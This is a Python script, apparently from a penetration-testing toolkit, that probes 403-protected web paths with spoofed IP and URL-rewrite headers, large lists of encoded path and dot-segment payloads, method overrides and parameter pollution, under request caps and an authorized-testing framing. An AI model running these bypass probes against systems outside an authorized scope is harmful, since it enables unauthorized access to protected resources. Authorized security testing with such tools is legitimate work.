#!/usr/bin/env python3
"""Bounded 403 / access-control bypass probe matrix for authorized testing.

Sends a small, rate-limited set of header, path-encoding, method, and parameter
variations against protected paths on *your* in-scope target. It records status,
length, body hash, redirect presence, cookie count, and server header; it never
stores or prints response bodies, cookies, or tokens.

Modes:
  baseline  one plain request per path; writes baseline.tsv
  headers   proxy/IP/host/URL-rewrite header trust probes
  paths     URL-encoding, dot-segment, semicolon, slash, case, extension probes
  methods   HEAD/OPTIONS/TRACE, optional write verbs, method-override headers
  params    duplicate-parameter pollution, debug flags, `_method` overrides
  all       headers + paths + methods + params in one run

Safety:
  * --max-requests defaults to 80; above 120 requires --confirm-authorized
  * hard cap is 500 requests per run
  * PUT/PATCH/DELETE are skipped unless --allow-write-methods is set
  * results are written at mode 0600
  * bodies are never logged; only status/length/hash/header presence

Exit codes: 0 candidate found, 1 none, 2 usage/gate, 3 all requests errored,
130 interrupted.
"""

import argparse
import hashlib
import http.client
import json
import os
import re
import ssl
import sys
import time
from urllib.parse import urlsplit

SKILL = "403-bypass"
HARD_MAX_REQUESTS = 500
CONFIRM_THRESHOLD = 120
MAX_BODY = 524288
UA = "humus-403-bypass/1.0"

# ---------------------------------------------------------------------------
# Header lists (deduplicated from the common 403 bypass header sets)
# ---------------------------------------------------------------------------

IP_HEADERS = (
    "X-Forwarded-For",
    "X-Forward-For",
    "X-Forwarder-For",
    "X-Forwarded-For-Original",
    "X-Real-IP",
    "X-Real-Ip",
    "Client-IP",
    "X-Client-IP",
    "X-Originating-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "X-Original-Remote-Addr",
    "X-Forwarded",
    "X-Forwarded-By",
    "X-True-IP",
    "X-Custom-IP-Authorization",
    "CF-Connecting-IP",
    "True-Client-IP",
    "X-Cluster-Client-IP",
    "Forwarded-For",
)

HOST_HEADERS = (
    "X-Forwarded-Host",
    "X-Host",
    "X-Http-Host-Override",
    "X-Forwarded-Server",
    "X-Original-Host",
)

URL_HEADERS = (
    "X-Original-URL",
    "X-Rewrite-URL",
    "X-HTTP-DestinationURL",
    "X-Http-Destinationurl",
    "Request-Uri",
    "Uri",
    "Url",
    "Proxy-Url",
    "Proxy-Host",
    "Base-Url",
    "Http-Url",
    "Redirect",
)

REFERER_HEADERS = ("Referer", "Referrer", "Refferer")

# ---------------------------------------------------------------------------
# Path payloads (suffixes unless they start with "/", then prefixes)
# ---------------------------------------------------------------------------

PATH_PAYLOADS = (
    # High-value core variants first so a small budget still covers them.
    "/", "/.", "..;/", "..;/..;/", "/..;/", "/.", "//", "///", ";", ";%2f..",
    "%2f", "%2e", "%2e/", "%2e%2e/", "%252e", "%252f", "%00", "%0d", "%09",
    "%20", "%23", "%3f", "?", "??", "?#", "?;", "#", "#?", ".json", ".html",
    ".php", "%20", "..", "../", "..%2f", "..%00/", "..%0d/", "..%ff/", "..\\",
    "/%2e", "/%2f", "/%2e%2e", "/%2e%2e/", "/%252e%252e%252f/", "/%252f",
    "/..", "/../", "/../..", "/..;/", "/.;/", "/;//", "/x/../", "/x/..;/",
    "//../", "//..;/", "///..", "///../", ";%2f", ";%2f..", ";%09", ";x",
    ";/..", ";/../", ";//", ";//..", ";?", ";x/", ";x;", "%3b", "%3b%09",
    "%3b%2f..", "%3b%2f%2e%2e", "%3b//%2f../", "%3f", "%3f%3f", "%3f.php",
    "%3f%23", "%23", "%23%3f", "%2f%20%23", "%2f%23", "%2f%3f", "%2f%3f/",
    "%2f%3b%2f", "%2f%3b%2f%2f", "%2f;?", "%2f?;", "%2f/%2f", "%2f%2f%2f",
    "%2f//", "/%20", "/%20%23", "/%20#", "/%23", "/?", "/?;", "/;", "/;/",
    "/;//", "/;?", "/;x", "/;x/", "/#", "//..", "//../", "//..;", "//./",
    "//.;/", "///..;", "///..;/", "///..;//", "//;/", "///", "///..//",
    "///..;/", "///..;//", "/..%2f", "/..%2f..%2f", "/..%2f..%2f..%2f",
    "/../../", "/../../..", "/../..//", "/../..;//", "/../.;/../", "/..//",
    "/..//../", "/..//..;/", "/../;/", "/../;/../", "/..;%2f", "/..;%2f..;%2f",
    "/..;%2f..;%2f..;%2f", "/..;/../", "/..;/..;/", "/..;//", "/..;//../",
    "/..;//..;/", "/..;/;/", "/..;/;/..;/", "/.//", "/.;//", "//..;/", "/x/..//",
    "/x/../;/", "/x/..;//", "/x/..;/;/", "/x//../", "/x//..;/", "/x/;/../",
    "/x/;/..;/", ";%09..", ";%09..;", ";%09;", ";%2F..", ";%2f%2e%2e",
    ";%2f%2e%2e%2f%2e%2e%2f%2f", ";%2f%2f/../", ";%2f..", ";%2f..%2f%2e%2e%2f%2f",
    ";%2f..%2f..%2f%2f", ";%2f..%2f/", ";%2f..%2f/..%2f", ";%2f..%2f/../",
    ";%2f../%2f..%2f", ";%2f../%2f../", ";%2f..//..%2f", ";%2f..//../",
    ";%2f..///", ";%2f..///;", ";%2f..//;/", ";%2f..//;/;", ";%2f../;//",
    ";%2f../;/;/", ";%2f../;/;/;", ";%2f..;///", ";%2f..;//;/", ";%2f..;/;//",
    ";%2f/%2f../", ";%2f//..%2f", ";%2f//../", ";%2f//..;/", ";%2f/;/../",
    ";%2f/;/..;/", ";%2f;//../", ";%2f;/;/..;/", ";/%2e%2e", ";/%2e%2e%2f%2f",
    ";/%2e%2e%2f/", ";/%2e%2e/", ";/%2e.", ";/%2f%2f../", ";/%2f/..%2f",
    ";/%2f/../", ";/.%2e", ";/.%2e/%2e%2e/%2f", ";/..", ";/..%2f",
    ";/..%2f%2f../", ";/..%2f..%2f", ";/..%2f/", ";/..%2f//", ";/../",
    ";/../%2f/", ";/../..", ";/../..//", ";/.././../", ";/../.;/../",
    ";/..//", ";/..//%2e%2e/", ";/..//%2f", ";/..//../", ";/..///",
    ";/../;/", ";/../;/../", ";/..;", ";/.;.", ";//%2f../", ";//..",
    ";//../..", ";///..", ";///../", ";///..//", "%2f/%2f", "%2f//",
    "..;", "..;/", "..;%2f", ".htm", ".htm8", ".bak", ".old", ".zip",
    ".tar", ".gz", ".txt", ".xml", ".js", "~", ".swp", ".swo", "/index.php",
    "/index.html", "/index", "/admin", "/%00", "/%0d", "/%ff", "/%09", "/%3b/",
    "/%3f/", "/%3f%23", "..%5c/", "..%ff/", "..%ff/;", "..%ff;/", "..%0d/;",
    "..%0d;/", "..%00/;", "..%00;/", "..%00/", "..;%00/", "..;%0d/", "..;%ff/",
    "..;\\", "..;\\;", "..\\", "..\\;", "%09%3b", "%09..", "%09;", "/%2e/",
    "/%2e//", "/%2e%2e%2f/", "/%2e%2e%3b/", "/%2e%2e/", "/%2e%2f/", "/%2e%3b/",
    "/%2e%3b//", "/%2e/", "/%2e//", "/%3b/", "/..%2f", "/..%2f/", "/..;",
    "/..;%2f", "/..;/", "//;", "//;/", "///;", "/;", "/;/", "/;//", "/;x",
    "/.//", "/.;//", "/x/..", "/x/../", "/x/..//", "/x/../;/", "/x/..;/",
    "/x/..;//", "/x/..;/;/", "/x//../", "/x//..;/", "/x/;/../", "/x/;/..;/",
    "/?", "/?;", "/#", "/%23", "/%20", "/%20#", "/%20%23", "/%23", "?",
    "?#", "?.php", "?;", "??", "///", "/%2f/", "x/../", "x/..;/", ";/../;",
)


def log(msg):
    print(f"[{SKILL}] {msg}", file=sys.stderr)


def die(msg):
    print(f"ERROR: {msg}", file=sys.stderr)
    sys.exit(2)


def read_cookie_file(path):
    """Read COOKIE_HEADER= from a 03-login-process .env file or a plain file."""
    try:
        fh = open(path, "r", encoding="utf-8")
    except OSError as exc:
        die(f"cannot read cookie file {path}: {exc.strerror}")
    with fh:
        for raw in fh:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            if "COOKIE_HEADER=" in line:
                value = line.split("COOKIE_HEADER=", 1)[1].strip()
                if len(value) >= 2 and value[0] == value[-1] and value[0] in "'\"":
                    value = value[1:-1]
                return value
            if "=" not in line:
                return line
    die(f"no COOKIE_HEADER found in {path}")


def slug(value):
    value = re.sub(r"[^A-Za-z0-9]+", "-", value).strip("-").lower()
    return value or "v"


def validate_path(path):
    if not path.startswith("/"):
        die(f"--path must start with '/': {path!r}")
    if re.search(r"[\s\x00-\x1f]", path):
        die(f"--path contains whitespace or control characters: {path!r}")
    if "://" in path or "?" in path or "#" in path:
        die(f"--path must be a clean path without scheme/query/fragment: {path!r}")
    if ".." in path:
        die(f"--path must not contain '..': {path!r}")
    if len(path) > 200:
        die("--path is too long")
    return path


# ---------------------------------------------------------------------------
# Raw HTTP client: preserves wire path exactly (no dot-segment collapsing)
# ---------------------------------------------------------------------------

def make_connection(args):
    if args._scheme == "https":
        if args.insecure:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        else:
            context = ssl.create_default_context()
        return http.client.HTTPSConnection(
            args._host, args._port, timeout=args.timeout, context=context
        )
    return http.client.HTTPConnection(args._host, args._port, timeout=args.timeout)


def request(args, method, target, headers=None):
    headers = dict(headers or {})
    started = time.monotonic()
    conn = make_connection(args)
    try:
        conn.putrequest(method, target, skip_host=True, skip_accept_encoding=True)
        has_host = any(name.lower() == "host" for name in headers)
        if not has_host:
            conn.putheader("Host", args._host_header)
        for name, value in headers.items():
            conn.putheader(name, value)
        conn.putheader("User-Agent", UA)
        conn.putheader("Accept", "*/*")
        conn.putheader("Connection", "close")
        conn.endheaders()
        response = conn.getresponse()
        body = response.read(MAX_BODY)
        raw_headers = response.getheaders()
    except (OSError, http.client.HTTPException, ValueError) as exc:
        return {
            "status": 0,
            "bytes": 0,
            "sha12": "-",
            "location": 0,
            "loc_len": 0,
            "cookies": 0,
            "server": "-",
            "ctype": "-",
            "elapsed_ms": int((time.monotonic() - started) * 1000),
            "error": type(exc).__name__,
        }
    finally:
        conn.close()

    location = ""
    cookies = 0
    server = ""
    ctype = ""
    for name, value in raw_headers:
        lower = name.lower()
        if lower == "location":
            location = value or ""
        elif lower == "set-cookie":
            cookies += 1
        elif lower == "server":
            server = value or ""
        elif lower == "content-type":
            ctype = value or ""

    return {
        "status": response.status,
        "bytes": len(body),
        "sha12": hashlib.sha256(body).hexdigest()[:12],
        "location": 1 if location else 0,
        "loc_len": len(location),
        "cookies": cookies,
        "server": re.sub(r"[\t\r\n]", " ", server)[:40] or "-",
        "ctype": re.sub(r"[\t\r\n]", " ", ctype)[:40] or "-",
        "elapsed_ms": int((time.monotonic() - started) * 1000),
        "error": "",
    }


# ---------------------------------------------------------------------------
# Probe generation
# ---------------------------------------------------------------------------

def header_probes(path, args):
    host = args._host
    probes = []
    seen = set()

    def add(label, name, value, note):
        key = (name.lower(), value)
        if key in seen:
            return
        seen.add(key)
        probes.append((label, "GET", path, {name: value}, note))

    # High-value header trust first.
    for name in ("X-Forwarded-For", "X-Real-IP", "Client-IP", "X-Client-IP",
                 "X-Custom-IP-Authorization", "X-Originating-IP"):
        add(f"hdr-{slug(name)}", name, args.ip, "ip-trust")
    for name in ("X-Original-URL", "X-Rewrite-URL"):
        add(f"hdr-{slug(name)}-path", name, path, "url-rewrite")
        add(f"hdr-{slug(name)}-root", name, "/", "url-rewrite-root")
        add(f"hdr-{slug(name)}-loopback", name, f"http://127.0.0.1{path}",
            "url-rewrite-loopback")
    add("hdr-host-loopback", "Host", "127.0.0.1", "host-override")
    add("hdr-host-localhost", "Host", "localhost", "host-override")
    for name in HOST_HEADERS:
        add(f"hdr-{slug(name)}-host", name, host, "host-override")
        add(f"hdr-{slug(name)}-loopback", name, "127.0.0.1", "host-override")
    add("hdr-x-forwarded-port-443", "X-Forwarded-Port", "443", "port-trust")
    add("hdr-x-forwarded-port-80", "X-Forwarded-Port", "80", "port-trust")
    add("hdr-x-forwarded-scheme-https", "X-Forwarded-Scheme", "https",
        "scheme-trust")
    add("hdr-x-forwarded-scheme-http", "X-Forwarded-Scheme", "http",
        "scheme-trust")
    add("hdr-x-forwarded-proto-https", "X-Forwarded-Proto", "https",
        "scheme-trust")
    add("hdr-front-end-https", "Front-End-Https", "on", "scheme-trust")
    for name in REFERER_HEADERS:
        add(f"hdr-{slug(name)}-path", name, f"https://{host}{path}",
            "referer-trust")
        add(f"hdr-{slug(name)}-loopback", name, f"http://127.0.0.1{path}",
            "referer-trust")
    add("hdr-forwarded", "Forwarded",
        f"for={args.ip};proto=https;host={host}", "forwarded-trust")

    # Tail of the classic header set.
    for name in IP_HEADERS:
        add(f"hdr-{slug(name)}", name, args.ip, "ip-trust")
    for name in URL_HEADERS:
        add(f"hdr-{slug(name)}-path", name, path, "url-rewrite")
        add(f"hdr-{slug(name)}-loopback", name, f"http://127.0.0.1{path}",
            "url-rewrite-loopback")
        add(f"hdr-{slug(name)}-host", name, f"https://{host}{path}",
            "url-rewrite-host")
    for name in HOST_HEADERS:
        add(f"hdr-{slug(name)}-localhost", name, "localhost", "host-override")
    add("hdr-x-forwarded-port-8080", "X-Forwarded-Port", "8080", "port-trust")
    add("hdr-x-forwarded-port-8443", "X-Forwarded-Port", "8443", "port-trust")
    add("hdr-x-forwarded-proto-http", "X-Forwarded-Proto", "http",
        "scheme-trust")
    add("hdr-x-http-method-override", "X-HTTP-Method-Override", "GET",
        "method-override")
    add("hdr-x-method-override", "X-Method-Override", "GET",
        "method-override")

    return probes


def apply_payload(path, payload):
    if payload.startswith("/"):
        if payload.endswith("/"):
            return payload + path.lstrip("/")
        return payload + path
    base = path.rstrip("/") or "/"
    return base + payload


def path_probes(path, args):
    targets = []
    seen = set()

    def add(value):
        if not value.startswith("/"):
            value = "/" + value
        if value in seen:
            return
        seen.add(value)
        targets.append(value)

    add(path)

    # High-value variants first so a small budget still covers them.
    add(path + "/")
    add(path + "//")
    add(path + "/.")
    add(path + "/..")
    add(path + "/..;/")
    add(path + "..;/")
    add(path + ";")
    add(path + ";?")
    add(path + "?")
    add(path + "??")
    add(path + "%20")
    add(path + "%09")
    add(path + "%00")
    add(path + "%ff")
    add(path + ".json")
    add(path + ".html")
    add(path + ".bak")
    add(path + "~")
    add(path + "/index.php")
    stripped = path.lstrip("/")
    add("/;" + stripped)
    add("/;" + stripped + "/")
    add("/%2e/" + stripped)
    add("/%2e%2e/" + stripped)
    add("/%2f" + stripped)
    add("//" + stripped)
    add("/%2f/" + stripped)
    add("something;" + path)
    if path.islower():
        add(path.upper())
    for idx, char in enumerate(path):
        if char.isalpha():
            add(path[:idx] + "%{:02x}".format(ord(char.lower())) + path[idx + 1:])
            add(path[:idx] + "%{:02X}".format(ord(char.lower())) + path[idx + 1:])
    if stripped and stripped[0].isalpha():
        add("/%25{:02x}".format(ord(stripped[0].lower())) + stripped[1:])

    for payload in PATH_PAYLOADS:
        add(apply_payload(path, payload))

    probes = []
    for idx, target in enumerate(targets, 1):
        probes.append((f"path-{idx:03d}", "GET", target, {}, "path-variant"))
    return probes


def method_probes(path, args):
    host = args._host
    probes = [
        ("method-head", "HEAD", path, {}, "method"),
        ("method-options", "OPTIONS", path, {}, "method"),
        ("method-trace", "TRACE", path, {}, "method"),
        ("method-post", "POST", path, {"Content-Length": "0"}, "method"),
        ("method-override-header", "POST", path,
         {"X-HTTP-Method-Override": "GET", "Content-Length": "0"},
         "method-override"),
        ("method-override-header2", "POST", path,
         {"X-Method-Override": "GET", "Content-Length": "0"},
         "method-override"),
        ("method-absolute-form", "GET", f"http://{host}{path}", {},
         "absolute-form"),
        ("method-host-absolute", "GET", f"https://{host}{path}", {},
         "absolute-form"),
        ("method-get-empty-body", "GET", path, {"Content-Length": "0"},
         "method"),
    ]
    if args.allow_write_methods:
        for name in ("PUT", "PATCH", "DELETE"):
            probes.append((f"method-{name.lower()}", name, path,
                           {"Content-Length": "0"}, "method-write"))
    return probes


DEFAULT_PARAMS = (
    "admin", "role", "user", "id", "debug", "internal", "access", "test",
    "user_id", "account", "redirect", "url", "next", "path", "page", "file",
)


def param_probes(path, args):
    base = path
    names = args.param or list(DEFAULT_PARAMS)
    probes = []
    seen = set()

    def add(label, query, note="param-pollution"):
        target = f"{base}?{query}"
        if target in seen:
            return
        seen.add(target)
        probes.append((label, "GET", target, {}, note))

    for name in names:
        name = name.strip()
        if not re.fullmatch(r"[A-Za-z0-9_.\[\]-]{1,40}", name):
            die(f"invalid --param name: {name!r}")
        for idx, query in enumerate((
            f"{name}=1&{name}=2",
            f"{name}=2&{name}=1",
            f"{name}=user&{name}=admin",
            f"{name}=admin&{name}=user",
            f"{name}=true&{name}=false",
            f"{name}=false&{name}=true",
            f"{name}=%00",
            f"{name}=../{base.lstrip('/')}",
            f"{name}=%2f{base.lstrip('/')}",
            f"{name}=http://127.0.0.1{base}",
            f"{name}[]=admin",
            f"{name}=admin%00",
            f"{name}=1%26{name}=2",
            f"{name}=1;{name}=2",
            f"{name}=1%3b{name}=2",
            f"{name}=1&{name}=../{base.lstrip('/')}",
        ), 1):
            add(f"param-{slug(name)}-{idx:02d}", query)
    for query in (
        "admin=1", "isAdmin=true", "role=admin", "debug=1", "test=1",
        "internal=1", "_method=GET", "method=GET", "access=1",
        "privileged=true", "bypass=1", "admin=true", "is_admin=1",
        "user=admin", "login=admin", "view=admin", "format=json",
    ):
        add("param-global-" + slug(query), query, "param-flag")
    return probes


def build_cases(args):
    cases = []
    for path in args.paths:
        if args.mode in ("headers", "all"):
            cases.extend(header_probes(path, args))
        if args.mode in ("paths", "all"):
            cases.extend(path_probes(path, args))
        if args.mode in ("methods", "all"):
            cases.extend(method_probes(path, args))
        if args.mode in ("params", "all"):
            cases.extend(param_probes(path, args))
    if args.only:
        try:
            pattern = re.compile(args.only)
        except re.error as exc:
            die(f"invalid --only regex: {exc}")
        cases = [case for case in cases if pattern.search(case[0])]
    return cases


# ---------------------------------------------------------------------------
# Baseline handling
# ---------------------------------------------------------------------------

BASELINE_COLUMNS = (
    "mode", "label", "method", "path", "status", "bytes", "sha12", "location",
    "loc_len", "cookies", "server", "class", "delta", "note",
)


def row_for(args, mode, label, method, path, headers, note, baseline=None):
    result = request(args, method, path, headers)
    row = {
        "mode": mode,
        "label": label,
        "method": method,
        "path": path,
        "status": result["status"],
        "bytes": result["bytes"],
        "sha12": result["sha12"],
        "location": result["location"],
        "loc_len": result["loc_len"],
        "cookies": result["cookies"],
        "server": result["server"],
        "ctype": result["ctype"],
        "class": "",
        "delta": "-",
        "note": note,
        "error": result["error"],
        "elapsed_ms": result["elapsed_ms"],
    }
    if baseline is None:
        row["class"] = "baseline" if result["status"] else "error"
        return row
    row["class"] = classify(row, baseline, method)
    if baseline["status"]:
        same = row["status"] == baseline["status"]
        close = abs(row["bytes"] - baseline["bytes"]) <= 8
        row["delta"] = "same" if same and close else "diff"
    return row


def classify(row, baseline, method):
    status = row["status"]
    base_status = baseline["status"]
    if not status:
        return "error"
    if method in ("OPTIONS", "TRACE", "HEAD") and status < 400 and base_status >= 400:
        return "method-info"
    if 200 <= status < 300:
        if status == base_status and row["sha12"] == baseline["sha12"]:
            return "baseline-page"
        if base_status >= 400:
            if row["sha12"] == baseline["sha12"]:
                return "soft-403"
            return "candidate"
        return "changed"
    if 300 <= status < 400:
        return "redirect"
    if status == 401:
        return "auth-required"
    if status == 404:
        return "not-found"
    if status == 405:
        return "method-not-allowed"
    if status >= 400:
        return "blocked"
    return "other"


def read_baseline_file(path, args):
    baseline = {}
    try:
        fh = open(path, "r", encoding="utf-8")
    except OSError as exc:
        die(f"cannot read baseline file {path}: {exc.strerror}")
    with fh:
        header = fh.readline().rstrip("\n").split("\t")
        try:
            index = {name: header.index(name) for name in
                     ("mode", "method", "path", "status", "bytes", "sha12")}
        except ValueError:
            die(f"{path} is not a baseline TSV")
        for line in fh:
            parts = line.rstrip("\n").split("\t")
            if len(parts) <= max(index.values()):
                continue
            if parts[index["mode"]] != "baseline":
                continue
            if parts[index["method"]] != "GET":
                continue
            key = parts[index["path"]]
            baseline[key] = {
                "status": int(parts[index["status"]] or 0),
                "bytes": int(parts[index["bytes"]] or 0),
                "sha12": parts[index["sha12"]],
            }
    for target in args.paths:
        if target not in baseline:
            die(f"baseline file has no GET row for {target}; rerun --mode baseline")
    if not baseline:
        die(f"baseline file {path} is empty")
    return baseline


# ---------------------------------------------------------------------------
# Output
# ---------------------------------------------------------------------------

def clean(value):
    return str(value).replace("\t", " ").replace("\r", " ").replace("\n", " ")


def write_tsv(path, rows):
    columns = BASELINE_COLUMNS
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as fh:
        fh.write("\t".join(columns) + "\n")
        for row in rows:
            fh.write("\t".join(clean(row.get(col, "")) for col in columns) + "\n")
    os.chmod(path, 0o600)


def write_json(path, payload):
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as fh:
        json.dump(payload, fh, indent=2, sort_keys=True)
        fh.write("\n")
    os.chmod(path, 0o600)


def summarize(args, rows, baselines, truncated):
    counts = {}
    for row in rows:
        counts[row["class"]] = counts.get(row["class"], 0) + 1
    candidates = [
        {
            "label": row["label"],
            "method": row["method"],
            "path": row["path"],
            "status": row["status"],
            "bytes": row["bytes"],
            "delta": row["delta"],
            "note": row["note"],
        }
        for row in rows
        if row["class"] in ("candidate", "redirect")
    ]
    return {
        "target": args.base,
        "mode": args.mode,
        "paths": args.paths,
        "requests": len(rows),
        "counts": counts,
        "candidates": candidates,
        "truncated": truncated,
        "baseline": {
            path: {"status": item["status"], "bytes": item["bytes"]}
            for path, item in baselines.items()
        },
        "note": "bodies and cookies are never stored; only status/length/hash",
    }


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="Bounded 403 / access-control bypass probe matrix.",
        epilog=(
            "Example: bypass403.py --base https://app.example.com "
            "--path /admin --mode headers "
            "--out workspace/app.example.com/analyzed/403-bypass/headers"
        ),
    )
    parser.add_argument("--base", required=True, help="in-scope base URL")
    parser.add_argument("--path", action="append", default=[],
                        help="protected path (repeatable, max 4)")
    parser.add_argument("--mode", default="headers",
                        choices=("baseline", "headers", "paths", "methods",
                                 "params", "all"))
    parser.add_argument("--cookie", default="", help="Cookie header value")
    parser.add_argument("--cookie-file", default="",
                        help="03-login-process .env with COOKIE_HEADER")
    parser.add_argument("--header", action="append",
                        help="extra 'Name: value' header (repeatable)")
    parser.add_argument("--ip", default="127.0.0.1",
                        help="spoof value for IP-trust headers (default 127.0.0.1)")
    parser.add_argument("--param", action="append",
                        help="parameter name for parameter pollution (repeatable)")
    parser.add_argument("--only", default="",
                        help="regex filter applied to probe labels")
    parser.add_argument("--allow-write-methods", action="store_true",
                        help="include PUT/PATCH/DELETE (only when policy permits)")
    parser.add_argument("--baseline-file", default="",
                        help="reuse a baseline.tsv instead of re-requesting")
    parser.add_argument("--rate", type=float, default=2.0,
                        help="requests per second (default 2)")
    parser.add_argument("--max-requests", type=int, default=80,
                        help="request budget for this run (default 80)")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--insecure", action="store_true",
                        help="skip TLS verification")
    parser.add_argument("--confirm-authorized", action="store_true",
                        help="confirm policy permits this volume of probes")
    parser.add_argument("--out", required=True, help="results directory")
    args = parser.parse_args()

    parts = urlsplit(args.base)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        die("--base must be an http:// or https:// URL with a host")
    if parts.username or parts.password:
        die("--base must not contain credentials")
    args._scheme = parts.scheme
    args._host = parts.hostname
    args._port = parts.port or (443 if parts.scheme == "https" else 80)
    default_port = 443 if parts.scheme == "https" else 80
    args._host_header = args._host if args._port == default_port else f"{args._host}:{args._port}"

    if not args.path:
        die("--path is required (repeatable, max 4)")
    if len(args.path) > 4:
        die("at most 4 --path values per run")
    args.paths = [validate_path(path) for path in args.path]

    if args.max_requests < 1:
        die("--max-requests must be >= 1")
    if args.max_requests > HARD_MAX_REQUESTS:
        die(f"--max-requests is capped at {HARD_MAX_REQUESTS}")
    if args.max_requests > CONFIRM_THRESHOLD and not args.confirm_authorized:
        die(
            f"more than {CONFIRM_THRESHOLD} probes requires --confirm-authorized. "
            "Pass it only when the program policy permits this request volume."
        )
    if args.rate < 0:
        die("--rate must be non-negative")
    if args.timeout <= 0:
        die("--timeout must be positive")

    extra_headers = {}
    for header in args.header or []:
        if ":" not in header:
            die(f"--header expects 'Name: value', got {header!r}")
        name, value = header.split(":", 1)
        if "\n" in name or "\n" in value or "\r" in name or "\r" in value:
            die("--header must be a single line")
        extra_headers[name.strip()] = value.strip()

    cookie = args.cookie
    if not cookie and args.cookie_file:
        cookie = read_cookie_file(args.cookie_file)
    if cookie:
        extra_headers["Cookie"] = cookie

    out_dir = os.path.abspath(args.out)
    os.makedirs(out_dir, mode=0o700, exist_ok=True)
    tsv_path = os.path.join(out_dir, f"{args.mode}.tsv")
    json_path = os.path.join(out_dir, f"{args.mode}.json")
    baseline_path = os.path.join(out_dir, "baseline.tsv")

    if args.mode == "baseline":
        cases = []
    else:
        cases = build_cases(args)

    if args.baseline_file:
        baselines = read_baseline_file(args.baseline_file, args)
        baseline_rows = []
        pending_paths = []
    else:
        baselines = {}
        baseline_rows = []
        pending_paths = list(args.paths)

    delay = 1.0 / args.rate if args.rate > 0 else 0.0

    # Baseline requests, unless a file was provided.
    for path in pending_paths:
        if len(baseline_rows) + 1 > args.max_requests:
            log(f"request budget {args.max_requests} reached during baseline")
            break
        row = row_for(args, "baseline", f"baseline-{slug(path)}", "GET", path,
                      extra_headers, "baseline")
        baseline_rows.append(row)
        baselines[path] = row
        if delay:
            time.sleep(delay)

    for path in args.paths:
        base = baselines.get(path)
        if not base:
            die(f"no baseline for {path}; rerun --mode baseline")
        if base["status"] != 403:
            log(f"note: baseline {path} returned {base['status']}, not 403")

    # Budget the probe bodies.
    remaining = args.max_requests - len(baseline_rows)
    truncated = False
    if len(cases) > remaining:
        truncated = True
        log(f"note: {len(cases)} probes exceed budget {remaining}; truncating")
        cases = cases[: max(0, remaining)]

    rows = []
    interrupted = False
    try:
        for idx, (label, method, target, headers, note) in enumerate(cases, 1):
            merged = dict(extra_headers)
            merged.update(headers)
            matching = [
                path for path in args.paths
                if target == path or target.startswith(path) or path in target
            ]
            base_path = max(matching, key=len) if matching else args.paths[0]
            base = baselines[base_path]
            row = row_for(args, args.mode, label, method, target, merged, note,
                          baseline=base)
            rows.append(row)
            if delay and idx < len(cases):
                time.sleep(delay)
    except KeyboardInterrupt:
        interrupted = True
        log("interrupted; writing partial results")

    all_rows = baseline_rows + rows
    if args.mode == "baseline":
        write_tsv(baseline_path, all_rows)
    else:
        write_tsv(tsv_path, all_rows)
        if baseline_rows:
            write_tsv(baseline_path, baseline_rows)
    summary = summarize(args, rows, baselines, truncated)
    write_json(json_path, summary)

    candidates = summary["candidates"]
    errors = sum(1 for row in rows if row["class"] == "error")
    log(
        f"mode={args.mode} requests={len(all_rows)} "
        f"candidates={len(candidates)} errors={errors} "
        f"truncated={str(truncated).lower()} tsv="
        f"{baseline_path if args.mode == 'baseline' else tsv_path}"
    )
    for item in candidates[:12]:
        log(f"  {item['label']} {item['method']} {item['path']} -> {item['status']}")
    if interrupted:
        return 130
    if candidates:
        return 0
    if errors and errors == len(rows):
        return 3
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
